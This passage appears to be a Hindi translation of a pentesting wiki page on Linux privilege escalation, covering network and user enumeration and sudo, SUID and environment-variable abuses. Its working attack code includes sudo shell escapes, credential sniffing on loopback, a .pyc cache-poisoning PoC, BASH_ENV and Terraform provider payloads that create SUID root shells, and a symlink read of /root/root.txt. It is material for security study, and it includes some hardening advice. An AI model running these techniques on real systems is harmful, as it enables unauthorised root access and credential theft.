यदि आपको पता चलता है कि आप **`runc`** कमांड का उपयोग कर सकते हैं, तो निम्न पृष्ठ पढ़ें, क्योंकि **आप विशेषाधिकार बढ़ाने के लिए इसका दुरुपयोग कर सकते हैं**]:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus एक परिष्कृत **अंतर-प्रक्रिया संचार (IPC) प्रणाली** है, जो अनुप्रयोगों को कुशलतापूर्वक एक-दूसरे के साथ संवाद करने और डेटा साझा करने में सक्षम बनाती है। आधुनिक Linux सिस्टम को ध्यान में रखकर डिज़ाइन किया गया, यह अनुप्रयोगों के बीच विभिन्न प्रकार के संचार के लिए एक मज़बूत ढाँचा प्रदान करता है।<sup>[[16]](#references)</sup>

यह प्रणाली बहुमुखी है और मूलभूत IPC का समर्थन करती है, जो प्रक्रियाओं के बीच डेटा के आदान-प्रदान को बेहतर बनाता है—यह **उन्नत UNIX डोमेन सॉकेट** जैसा है। इसके अलावा, यह घटनाओं या संकेतों को प्रसारित करने में मदद करता है, जिससे सिस्टम के घटकों के बीच सहज एकीकरण को बढ़ावा मिलता है। उदाहरण के लिए, आने वाली कॉल के बारे में Bluetooth डेमन का संकेत म्यूज़िक प्लेयर को आवाज़ म्यूट करने के लिए प्रेरित कर सकता है, जिससे उपयोगकर्ता का अनुभव बेहतर होता है। इसके अतिरिक्त, D-Bus एक दूरस्थ ऑब्जेक्ट सिस्टम का समर्थन करता है, जो अनुप्रयोगों के बीच सेवा अनुरोधों और मेथड इनवोकेशन को सरल बनाता है और उन प्रक्रियाओं को सुव्यवस्थित करता है जो पहले जटिल हुआ करती थीं।

D-Bus **अनुमति/अस्वीकृति मॉडल** पर काम करता है और मिलते-जुलते नीति नियमों के संयुक्त प्रभाव के आधार पर संदेशों की अनुमतियों (मेथड कॉल, सिग्नल उत्सर्जन आदि) का प्रबंधन करता है। ये नीतियाँ बस के साथ होने वाली अंतःक्रियाओं को निर्दिष्ट करती हैं और इन अनुमतियों का दुरुपयोग करके विशेषाधिकार बढ़ाने की संभावना पैदा कर सकती हैं।

`/etc/dbus-1/system.d/wpa_supplicant.conf` में ऐसी नीति का एक उदाहरण दिया गया है, जिसमें रूट उपयोगकर्ता को `fi.w1.wpa_supplicant1` का स्वामी होने और उसे संदेश भेजने तथा उससे संदेश प्राप्त करने की अनुमतियाँ दी गई हैं।

ऐसी नीतियाँ जिनमें कोई उपयोगकर्ता या समूह निर्दिष्ट नहीं है, सभी पर लागू होती हैं; वहीं "default" संदर्भ की नीतियाँ उन सभी पर लागू होती हैं जो अन्य विशिष्ट नीतियों के दायरे में नहीं आते।

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**यहाँ जानें कि D-Bus संचार की गणना और उसका शोषण कैसे करें:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**नेटवर्क**

नेटवर्क की गणना करना और मशीन की स्थिति का पता लगाना हमेशा दिलचस्प होता है।

### <span class="translation-source-anchor" id="generic-enumeration"></span>सामान्य गणना

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

यदि `/etc/inetd.conf` की कोई सक्रिय प्रविष्टि GNU Inetutils के `telnetd` को रूट के रूप में चलाती है, तो कॉन्फ़िगर किए गए बाइनरी संस्करण और स्थानीय लिसनर की जाँच करें, भले ही पोर्ट केवल लूपबैक से जुड़ा हो। GNU Inetutils 1.9.3 से 2.7 तक के संस्करणों में [Telnet प्रमाणीकरण को बायपास करने की समस्या](https://seclists.org/oss-sec/2026/q1/89) थी, जिसमें क्लाइंट द्वारा दिया गया `USER`, `login -f` तक पहुँच जाता था (CVE-2026-24061)। कोई प्रक्रिया या संस्करण स्ट्रिंग केवल एक संकेत है; इसे उजागर मानने से पहले विक्रेता के पैच की स्थिति और वास्तविक डेमन की पुष्टि करें। [Telnet गाइड](../../../network-services-pentesting/pentesting-telnet.md) में अधिक जानकारी है।

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>बाहरी कनेक्शन फ़िल्टरिंग की त्वरित प्रारंभिक जाँच

यदि होस्ट कमांड चला सकता है, लेकिन कॉलबैक विफल होते हैं, तो DNS, ट्रांसपोर्ट, प्रॉक्सी और रूट फ़िल्टरिंग की अलग-अलग शीघ्र जाँच करें:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>खुले पोर्ट

मशीन पर चल रही उन नेटवर्क सेवाओं की जाँच अवश्य करें जिनसे आप उस तक पहुँचने से पहले संपर्क नहीं कर पाए थे:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

लिसनर को बाइंड लक्ष्य के अनुसार वर्गीकृत करें:

- `0.0.0.0` / `[::]`: सभी स्थानीय इंटरफ़ेस पर उपलब्ध।
- `127.0.0.1` / `::1`: केवल स्थानीय (टनल/फ़ॉरवर्ड के लिए अच्छे उम्मीदवार)।
- विशिष्ट आंतरिक IP (उदा. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): आमतौर पर केवल आंतरिक नेटवर्क खंडों से ही पहुँच योग्य।

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>केवल-स्थानीय सेवाओं की जाँच का कार्यप्रवाह

जब आप किसी होस्ट पर कब्ज़ा कर लेते हैं, तो `127.0.0.1` से जुड़ी सेवाएँ अक्सर पहली बार आपके शेल से पहुँच योग्य हो जाती हैं। एक त्वरित स्थानीय कार्यप्रवाह यह है:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>नेटवर्क स्कैनर के रूप में LinPEAS (केवल-नेटवर्क मोड)

स्थानीय PE जाँचों के अलावा, linPEAS एक केंद्रित नेटवर्क स्कैनर के रूप में चल सकता है। यह `$PATH` में उपलब्ध बाइनरी का उपयोग करता है (आमतौर पर `fping`, `ping`, `nc`, `ncat`) और कोई टूल इंस्टॉल नहीं करता।

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

यदि आप `-d`, `-p` या `-i` को `-t` के बिना देते हैं, तो linPEAS शुद्ध नेटवर्क स्कैनर की तरह काम करता है (विशेषाधिकार-वृद्धि की बाकी जाँचें छोड़कर)।

### <span class="translation-source-anchor" id="sniffing"></span>ट्रैफ़िक सूँघना

जाँचें कि क्या आप ट्रैफ़िक सूँघ सकते हैं। यदि ऐसा कर सकते हैं, तो शायद आप कुछ क्रेडेंशियल प्राप्त कर पाएँ।

```
timeout 1 tcpdump
```

त्वरित व्यावहारिक जाँचें:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

लूपबैक (`lo`) पोस्ट-एक्सप्लॉइटेशन में विशेष रूप से उपयोगी है, क्योंकि कई केवल-आंतरिक सेवाएँ वहाँ टोकन/कुकी/क्रेडेंशियल उजागर करती हैं:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

अभी कैप्चर करें, बाद में विश्लेषण करें:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>उपयोगकर्ता

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>सामान्य गणना

जाँचें कि आप **कौन** हैं, आपके पास कौन-से **विशेषाधिकार** हैं, सिस्टम में कौन-से **उपयोगकर्ता** हैं, उनमें से कौन **लॉग इन** कर सकता है और किनके पास **रूट विशेषाधिकार हैं:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>बड़ी UID

Linux के कुछ संस्करण एक बग से प्रभावित थे, जो **UID > INT_MAX** वाले उपयोगकर्ताओं को विशेषाधिकार बढ़ाने की अनुमति देता है। अधिक जानकारी: [यहाँ](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [यहाँ](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) और [यहाँ](https://twitter.com/paragonsec/status/1071152249529884674)।<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
इसे **एक्सप्लॉइट करें** : **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>समूह

जाँचें कि क्या आप किसी ऐसे **समूह के सदस्य हैं** जो आपको रूट विशेषाधिकार दे सकता है:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>क्लिपबोर्ड

जाँचें कि क्या क्लिपबोर्ड में कोई दिलचस्प चीज़ है (यदि संभव हो)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>पासवर्ड नीति

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>ज्ञात पासवर्ड

यदि आप वातावरण का कोई **पासवर्ड जानते हैं** , तो उस पासवर्ड का उपयोग करके **हर उपयोगकर्ता के रूप में लॉग इन करने का प्रयास करें**।

### <span class="translation-source-anchor" id="su-brute"></span>Su ब्रूट फ़ोर्स

यदि आपको बहुत शोर मचाने से परेशानी नहीं है और कंप्यूटर पर `su` तथा `timeout` बाइनरी मौजूद हैं, तो आप [su-bruteforce](https://github.com/carlospolop/su-bruteforce) का उपयोग करके उपयोगकर्ताओं पर ब्रूट-फ़ोर्स आज़मा सकते हैं।\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) `-a` पैरामीटर के साथ उपयोगकर्ताओं पर ब्रूट-फ़ोर्स करने की कोशिश भी करता है।

## <span class="translation-source-anchor" id="writable-path-abuses"></span>लिखने योग्य PATH का दुरुपयोग

### <span class="translation-source-anchor" id="path-1"></span>$PATH

यदि आपको पता चलता है कि आप **$PATH के किसी फ़ोल्डर में लिख सकते हैं** , तो आप **लिखने योग्य फ़ोल्डर के अंदर बैकडोर बनाकर** विशेषाधिकार बढ़ा सकते हैं। इसके लिए किसी ऐसे कमांड का नाम इस्तेमाल करें जिसे कोई अन्य उपयोगकर्ता (आदर्श रूप से root) चलाने वाला हो और जो **आपके लिखने योग्य फ़ोल्डर से पहले मौजूद किसी फ़ोल्डर से लोड न हो** , बल्कि $PATH में आपके लिखने योग्य फ़ोल्डर से लोड हो।

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO और SUID

आपको sudo का उपयोग करके कुछ कमांड चलाने की अनुमति हो सकती है, या उन पर suid बिट सेट हो सकती है। इसे इस तरह जाँचें:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

कुछ **अनपेक्षित कमांड आपको फ़ाइलें पढ़ने और/या लिखने, यहाँ तक कि कोई कमांड चलाने की अनुमति देते हैं**।<sup>[[8]](#references)</sup> उदाहरण के लिए:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Sudo कॉन्फ़िगरेशन किसी उपयोगकर्ता को पासवर्ड जाने बिना, दूसरे उपयोगकर्ता के विशेषाधिकारों के साथ कुछ कमांड चलाने की अनुमति दे सकता है।

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

इस उदाहरण में, उपयोगकर्ता `demo` `root` के रूप में `vim` चला सकता है। अब root डायरेक्टरी में ssh कुंजी जोड़कर या `sh` चलाकर शेल पाना आसान है।

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>sudo स्क्रिप्ट में बिना उद्धरण वाला Bash तुलनात्मक परीक्षण

Bash में, `[[ "$protected" == $candidate ]]` का दायाँ पक्ष एक पैटर्न होता है। यदि root-विशेषाधिकारों के साथ चल सकने वाली sudo स्क्रिप्ट, कॉल करने वाले के नियंत्रण वाली फ़ाइल से `candidate` का मान भरती है, तो `prefix*` जैसा मान संरक्षित स्ट्रिंग की शुरुआत से मेल खा सकता है। इसके बाद सफलता और त्रुटि के अलग-अलग रास्ते एक प्रीफ़िक्स ओरेकल उजागर कर सकते हैं। जब अक्षरशः समानता चाहिए, तो दाएँ पक्ष को उद्धरणों में रखें (`[[ "$protected" == "$candidate" ]]`)। बिना उद्धरण वाली तुलना को शोषण योग्य मानने से पहले, sudo के वास्तविक आर्ग्युमेंट, इनपुट का स्रोत और शाखाओं का दिखाई देने वाला व्यवहार जाँचें। [GNU Bash मैनुअल](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) इस पैटर्न के व्यवहार को परिभाषित करता है।

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>sudo के अंतर्गत PrusaSlicer प्रोजेक्ट फ़ाइलें

`prusaslicer` या `prusa-slicer` के लिए बिना किसी प्रतिबंध वाला, रूट-क्षमता युक्त sudo अनुदान समीक्षा योग्य है, यदि कॉल करने वाला उपयोगकर्ता स्लाइस किए जा रहे `.3mf` प्रोजेक्ट को चुन सकता है। किसी प्रोजेक्ट में ऐसी पोस्ट-प्रोसेसिंग स्क्रिप्ट हो सकती है जो G-code निर्यात किए जाने पर चलती है; खास तौर पर तैयार किए गए प्रोजेक्ट PrusaSlicer के संस्करण 2.6.1 तक में कमांड चला सकते थे ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268))। विशेषाधिकार सीमा तक पहुँचना संभव है या नहीं, यह निष्कर्ष निकालने से पहले प्रभावी sudo नियम, बाइनरी संस्करण और विक्रेता के पैच, प्रोजेक्ट का स्रोत, और यह पुष्टि करें कि संबंधित निर्यात पथ चलता है या नहीं। निश्चित प्रोजेक्ट आर्ग्युमेंट या प्रभावी `NOEXEC` नीति नतीजे को बदल सकती है। स्लाइसर का केवल इंस्टॉल होना विशेषाधिकार-वृद्धि का रास्ता सिद्ध नहीं करता।

### SETENV

यह निर्देश उपयोगकर्ता को कुछ चलाते समय **पर्यावरण चर सेट करने** की अनुमति देता है:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

यह उदाहरण, **HTB मशीन Admirer पर आधारित**, स्क्रिप्ट को रूट के रूप में चलाते समय कोई भी Python लाइब्रेरी लोड करने के लिए **PYTHONPATH हाइजैकिंग** के प्रति **असुरक्षित** था:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>sudo-अनुमत Python इम्पोर्ट में लिखने योग्य `__pycache__` / `.pyc` पॉइज़निंग

यदि कोई **sudo-अनुमत Python स्क्रिप्ट** ऐसे मॉड्यूल को इम्पोर्ट करती है जिसकी पैकेज डायरेक्टरी में **लिखने योग्य `__pycache__`** है, तो आप कैश की गई `.pyc` फ़ाइल बदलकर अगले इम्पोर्ट पर विशेषाधिकार-युक्त उपयोगकर्ता के रूप में कोड चला सकते हैं।<sup>[[30]](#references)</sup>

- यह क्यों काम करता है:
  - CPython बाइटकोड कैश को `__pycache__/module.cpython-<ver>.pyc` में रखता है।<sup>[[31]](#references)</sup>
  - इंटरप्रेटर **हेडर** (मैजिक + स्रोत से जुड़े टाइमस्टैम्प/हैश मेटाडेटा) को मान्य करता है, फिर उसके बाद संग्रहीत मार्शल किए गए कोड ऑब्जेक्ट को चलाता है।
  - यदि आप कैश की गई फ़ाइल को **हटा और फिर से बना** सकते हैं क्योंकि डायरेक्टरी लिखने योग्य है, तो रूट के स्वामित्व वाली लेकिन न लिखी जा सकने वाली `.pyc` फ़ाइल को फिर भी बदला जा सकता है।
- सामान्य रास्ता:
  - `sudo -l` में ऐसी Python स्क्रिप्ट या रैपर दिखाई देता है जिसे आप रूट के रूप में चला सकते हैं।
  - वह स्क्रिप्ट `/opt/app/`, `/usr/local/lib/...` आदि से स्थानीय मॉड्यूल इम्पोर्ट करती है।
  - इम्पोर्ट किए गए मॉड्यूल की `__pycache__` डायरेक्टरी आपके उपयोगकर्ता या सभी के लिए लिखने योग्य है।

त्वरित जाँच:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

यदि आप विशेषाधिकार-युक्त स्क्रिप्ट की जाँच कर सकते हैं, तो इम्पोर्ट किए गए मॉड्यूल और उनके कैश पथ की पहचान करें:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

दुरुपयोग की प्रक्रिया:

1. यदि Python ने अभी तक वैध कैश फ़ाइल नहीं बनाई है, तो उसे बनाने के लिए sudo-अनुमत स्क्रिप्ट एक बार चलाएँ।
2. वैध `.pyc` के पहले 16 बाइट पढ़ें और पॉइज़न की गई फ़ाइल में उनका फिर से उपयोग करें।
3. पेलोड कोड ऑब्जेक्ट संकलित करें, उसे `marshal.dumps(...)` करें, मूल कैश फ़ाइल मिटाएँ और मूल हेडर के साथ अपना दुर्भावनापूर्ण बाइटकोड रखकर नई फ़ाइल बनाएँ।
4. पेलोड को रूट के रूप में चलाने के लिए sudo-अनुमत स्क्रिप्ट फिर से चलाएँ।

महत्वपूर्ण टिप्पणियाँ:

- मूल हेडर का पुनः उपयोग करना महत्वपूर्ण है, क्योंकि Python कैश मेटाडेटा की तुलना स्रोत फ़ाइल से करता है, यह नहीं जाँचता कि बाइटकोड का मुख्य भाग वास्तव में स्रोत से मेल खाता है या नहीं।
- यह विशेष रूप से तब उपयोगी है जब स्रोत फ़ाइल रूट के स्वामित्व में हो और उसमें लिखना संभव न हो, लेकिन उसे रखने वाली `__pycache__` डायरेक्टरी में लिखा जा सकता हो।
- `PYTHONDONTWRITEBYTECODE=1` और `python -B` Python को नई `.pyc` फ़ाइलें लिखने से रोकते हैं; वे पहले से मान्य, हमलावर द्वारा बदले गए कैश को लोड करने से उसे **नहीं** रोकते। महत्वपूर्ण सीमा यह है कि क्या कम विशेषाधिकार वाला उपयोगकर्ता ऐसा कैश बदल सकता है जिसे विशेषाधिकार प्राप्त इम्पोर्ट स्वीकार करेगा। कैश किए गए बाइटकोड को लोड करने से पहले Python टाइमस्टैम्प/आकार या हैश मेटाडेटा की जाँच करता है। [Python इम्पोर्ट संदर्भ](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) और [कमांड-लाइन दस्तावेज़](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE) देखें।

न्यूनतम प्रूफ़-ऑफ़-कॉन्सेप्ट का स्वरूप:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- सुनिश्चित करें कि विशेषाधिकार प्राप्त Python इम्पोर्ट पथ की कोई भी डायरेक्टरी कम विशेषाधिकार वाले उपयोगकर्ताओं के लिए लिखने योग्य न हो, इसमें `__pycache__` भी शामिल है।
- कैश-डायरेक्टरी के स्वामित्व और अनुमतियों की जाँच करें, मौजूदा `.pyc` फ़ाइलों सहित। बाइटकोड लिखना अक्षम करने से नए कैश बनने की संभावना कम हो सकती है, लेकिन इससे ऐसा मौजूदा कैश निष्प्रभावी नहीं होता जिसे बदला जा सकता हो।
- लिखने योग्य स्थानीय Python मॉड्यूल और लिखने योग्य कैश डायरेक्टरी को उसी तरह देखें, जैसे रूट द्वारा चलाए जाने वाले लिखने योग्य शेल स्क्रिप्ट या साझा लाइब्रेरी को देखते हैं।

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>sudo env_keep के ज़रिए सुरक्षित रखा गया BASH_ENV → रूट शेल

यदि sudoers `BASH_ENV` को सुरक्षित रखता है (जैसे, `Defaults env_keep+="ENV BASH_ENV"`), तो किसी अनुमत कमांड को चलाते समय रूट के रूप में मनमाना कोड चलाने के लिए Bash के नॉन-इंटरैक्टिव स्टार्टअप व्यवहार का लाभ उठाया जा सकता है।<sup>[[24]](#references)</sup>

- यह क्यों काम करता है: नॉन-इंटरैक्टिव शेल के लिए, Bash लक्ष्य स्क्रिप्ट चलाने से पहले `$BASH_ENV` का मूल्यांकन करता है और उस फ़ाइल को सोर्स करता है। sudo के कई नियम किसी स्क्रिप्ट या शेल रैपर को चलाने की अनुमति देते हैं। यदि sudo द्वारा `BASH_ENV` सुरक्षित रखा जाता है, तो आपकी फ़ाइल रूट विशेषाधिकारों के साथ सोर्स की जाती है।<sup>[[23]](#references)</sup>

- Requirements:
  - ऐसा sudo नियम जिसे आप चला सकते हैं (कोई भी लक्ष्य जो `/bin/bash` को नॉन-इंटरैक्टिव रूप से चलाता हो, या कोई भी bash स्क्रिप्ट)।
  - `BASH_ENV` `env_keep` में मौजूद हो (`sudo -l` से जाँचें)।

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - `env_keep` से `BASH_ENV` (और `ENV`) हटाएँ; `env_reset` को प्राथमिकता दें।
  - sudo-अनुमत कमांड के लिए शेल रैपर इस्तेमाल न करें; न्यूनतम बाइनरी का उपयोग करें।
  - सुरक्षित रखे गए एनवायरनमेंट वेरिएबल इस्तेमाल होने पर sudo I/O लॉगिंग और अलर्टिंग पर विचार करें।

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>सुरक्षित रखे गए HOME के साथ sudo के ज़रिए Terraform (!env_reset)

जब sudo अधिक विशेषाधिकार वाले उपयोगकर्ता के रूप में Terraform चलाने की अनुमति देता है, तो `!env_reset` यह जाँचने का संकेत है कि उस विशिष्ट नियम में वास्तव में कौन-से एनवायरनमेंट वेरिएबल बने रहते हैं। कॉल करने वाले के लिए लिखने योग्य `.terraformrc` या `terraform.rc` को सक्रिय CLI कॉन्फ़िगरेशन मानने से पहले प्रभावी `HOME` या `TF_CLI_CONFIG_FILE` की पुष्टि करें। `provider_installation.dev_overrides` प्रविष्टि तभी मायने रखती है, जब निर्धारित Terraform कमांड उस प्रोवाइडर को लोड करे और कॉल करने वाला उसके निष्पादन योग्य को चुनी गई डायरेक्टरी में रख सके।<sup>[[25]](#references)</sup>

- आवश्यक प्रोवाइडर को किसी लिखने योग्य डायरेक्टरी पर निर्देशित करें और प्रोवाइडर के नाम पर एक दुर्भावनापूर्ण प्लगइन रखें (जैसे, `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform Go प्लगइन हैंडशेक में विफल हो जाएगा, लेकिन बंद होने से पहले पेलोड को रूट के रूप में चलाएगा और पीछे एक SUID शेल छोड़ जाएगा।

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VAR ओवरराइड + सिमलिंक सत्यापन बायपास

यदि sudo का विशिष्ट नियम उन्हें बनाए रखता है, तो Terraform वेरिएबल `TF_VAR_<name>` एनवायरनमेंट वेरिएबल के ज़रिए दिए जा सकते हैं। सोर्स-सिमलिंक से **पढ़ने** के लिए ऐसे प्रोवाइडर की भी ज़रूरत है जो लिंक को फ़ॉलो करे और सुरक्षित नतीजे को कॉलर द्वारा पढ़ी जा सकने वाली जगह पर कॉपी करे। डेस्टिनेशन-सिमलिंक पर **लिखने** के लिए अलग से कॉलर के नियंत्रण वाली डेस्टिनेशन एंट्री और ऐसा विशेषाधिकार-प्राप्त प्रोवाइडर चाहिए जो लिखते समय उसे फ़ॉलो करे; बाद में चलने वाला शेड्यूल्ड जॉब इसका सिर्फ़ एक संभावित परिणाम है। इनमें से किसी भी तरीके को आज़माने से पहले, केवल-पढ़ने वाले कमांड जैसे `sudo -l`, `stat` और `readlink` से सटीक sudo अनुमति, संबंधित `.tf` फ़ाइलें, चुना हुआ CLI कॉन्फ़िगरेशन और पाथ का स्वामित्व जाँचें। कमज़ोर शाब्दिक सत्यापन, जैसे `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")`, सिमलिंक को हल नहीं करते:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform सिमलिंक को हल करता है और असली `/root/root.txt` को हमलावर द्वारा पढ़ी जा सकने वाली जगह पर कॉपी करता है। पहले से डेस्टिनेशन सिमलिंक बनाकर विशेषाधिकार-प्राप्त पाथ में **लिखने** के लिए भी यही तरीका इस्तेमाल किया जा सकता है (जैसे, प्रोवाइडर का डेस्टिनेशन पाथ `/etc/cron.d/` के भीतर ले जाना)।

